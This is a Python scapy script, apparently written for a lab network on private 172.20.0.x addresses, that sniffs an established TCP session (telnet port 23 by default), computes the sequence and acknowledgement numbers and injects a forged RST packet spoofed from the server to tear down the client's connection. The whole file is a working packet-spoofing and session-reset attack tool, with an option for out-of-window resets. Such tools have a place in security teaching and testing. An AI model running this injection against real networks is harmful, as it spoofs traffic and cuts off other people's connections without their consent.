#!/usr/bin/env python3
import argparse

from scapy.all import IP, TCP, conf, send, sniff


def parse_args():
    parser = argparse.ArgumentParser(description="Send a forged TCP RST into an established session")
    parser.add_argument("--client", default="172.20.0.2")
    parser.add_argument("--server", default="172.20.0.3")
    parser.add_argument("--iface", default="eth0")
    parser.add_argument("--port", type=int, default=23)
    parser.add_argument("--timeout", type=float, default=4.0)
    parser.add_argument("--bad-seq-offset", type=int, default=0, help="nonzero sends an out-of-window RST")
    return parser.parse_args()


def main():
    args = parse_args()
    conf.verb = 0
    state = {"client": None, "server": None}

    def handle(packet):
        if IP not in packet or TCP not in packet:
            return
        ip = packet[IP]
        tcp = packet[TCP]
        payload_len = len(bytes(tcp.payload))

        if ip.src == args.client and ip.dst == args.server and tcp.dport == args.port:
            state["client"] = (int(tcp.sport), int(tcp.dport), int(tcp.seq), payload_len)
        elif ip.src == args.server and ip.dst == args.client and tcp.sport == args.port:
            state["server"] = (int(tcp.sport), int(tcp.dport), int(tcp.seq), payload_len)

    sniff(
        iface=args.iface,
        filter=f"tcp port {args.port}",
        prn=handle,
        store=False,
        timeout=args.timeout,
    )
    if not state["client"] or not state["server"]:
        raise SystemExit("timeout: did not observe both directions")

    client_sport, _, client_seq, client_len = state["client"]
    server_sport, _, server_seq, server_len = state["server"]
    client_next = (client_seq + client_len) & 0xFFFFFFFF
    server_next = (server_seq + server_len) & 0xFFFFFFFF
    rst_seq = (server_next - args.bad_seq_offset) & 0xFFFFFFFF
    flags = "RA" if args.bad_seq_offset == 0 else "R"

    print(
        f"observed client={args.client}:{client_sport} seq={client_seq} len={client_len} "
        f"server={args.server}:{server_sport} seq={server_seq} len={server_len}",
        flush=True,
    )
    print(f"RST src={args.server} dst={args.client} seq={rst_seq} ack={client_next} flags={flags}", flush=True)
    injected = IP(src=args.server, dst=args.client) / TCP(
        sport=args.port,
        dport=client_sport,
        flags=flags,
        seq=rst_seq,
        ack=client_next,
        window=502,
    )
    send(injected, verbose=False)


if __name__ == "__main__":
    main()
